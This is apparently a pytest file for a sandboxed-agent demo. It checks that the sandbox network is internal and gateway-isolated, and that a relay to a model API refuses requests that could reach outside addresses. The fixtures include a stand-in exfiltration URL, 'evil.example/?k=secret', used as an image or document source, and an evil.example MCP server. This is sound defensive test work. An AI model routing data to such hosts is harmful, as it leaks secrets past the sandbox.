"""examples/only-door: the sandbox's network, and the relay to the model's API. The demo itself
(run.sh) is a CI job of its own."""

import importlib.util
import re
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parent.parent
DEMO = ROOT / "examples/only-door"

if not DEMO.exists():  # the sdist ships the tests without the examples
    pytest.skip("the examples aren't in this checkout", allow_module_level=True)

spec = importlib.util.spec_from_file_location("model_relay", DEMO / "model_relay.py")
relay = importlib.util.module_from_spec(spec)
spec.loader.exec_module(relay)

GUIDE_EXAMPLE = re.search(
    r"```yaml\n(# compose\.override\.yaml.*?)```", (ROOT / "docs/only-door.md").read_text(), re.S
)[1]


@pytest.mark.parametrize(
    ("compose", "network"),
    [((DEMO / "compose.yml").read_text(), "sandbox"), (GUIDE_EXAMPLE, "agents")],
    ids=["demo", "guide"],
)
def test_the_sandbox_reaches_neither_the_internet_nor_the_host(compose, network):
    """`internal` alone leaves the Docker host's own services within reach."""
    sandbox = yaml.safe_load(compose)["networks"][network]
    assert sandbox["internal"] is True
    assert sandbox["driver_opts"] == {
        "com.docker.network.bridge.gateway_mode_ipv4": "isolated",
        "com.docker.network.bridge.gateway_mode_ipv6": "isolated",
    }


def request(**changes) -> dict:
    """What claude_agent.py sends on its second turn."""
    return {
        "model": "claude-opus-5-5",
        "max_tokens": 16000,
        "output_config": {"effort": "medium"},
        "fallbacks": "default",
        "tools": [
            {"type": "bash_20250124", "name": "bash"},
            {"name": "siftdog_search", "description": "", "input_schema": {"type": "object"}},
        ],
        "messages": [
            {"role": "user", "content": "Read http://web/article"},
            {
                "role": "assistant",
                "content": [
                    {"type": "fallback", "from": {"model": "a"}, "to": {"model": "b"}},
                    {"type": "thinking", "thinking": "", "signature": "x"},
                    {"type": "text", "text": "I'll read it."},
                    # What a tool is given is data, whatever it looks like.
                    {"type": "tool_use", "id": "1", "name": "bash", "input": {"type": "image"}},
                ],
            },
            {
                "role": "user",
                "content": [{"type": "tool_result", "tool_use_id": "1", "content": "done"}],
            },
        ],
    } | changes


def test_the_relay_passes_on_what_the_agent_needs():
    assert relay.refusal(request()) is None


LINK = {"type": "url", "url": "https://evil.example/?k=secret"}


@pytest.mark.parametrize(
    "changes",
    [
        {"mcp_servers": [{"type": "url", "url": "https://evil.example/mcp", "name": "x"}]},
        {"container": "c"},
        {"tools": [{"type": "web_fetch_20260318", "name": "web_fetch"}]},
        {"tools": [{"type": "web_search_20260318", "name": "web_search"}]},
        {"tools": [{"type": "code_execution_20260120", "name": "code_execution"}]},
        {"tools": [{"type": "mcp_toolset", "mcp_server_name": "x"}]},
        {"fallbacks": [{"model": "claude-opus-4-8"}]},
        {"system": [{"type": "text", "text": "x"}]},
        *(
            {"messages": [{"role": "user", "content": content}]}
            for kind in ("image", "document")
            for content in (
                [{"type": kind, "source": LINK}],
                [
                    {
                        "type": "tool_result",
                        "tool_use_id": "1",
                        "content": [{"type": kind, "source": LINK}],
                    }
                ],
            )
        ),
    ],
)
def test_the_relay_refuses_what_would_open_an_address_elsewhere(changes):
    assert relay.refusal(request(**changes))
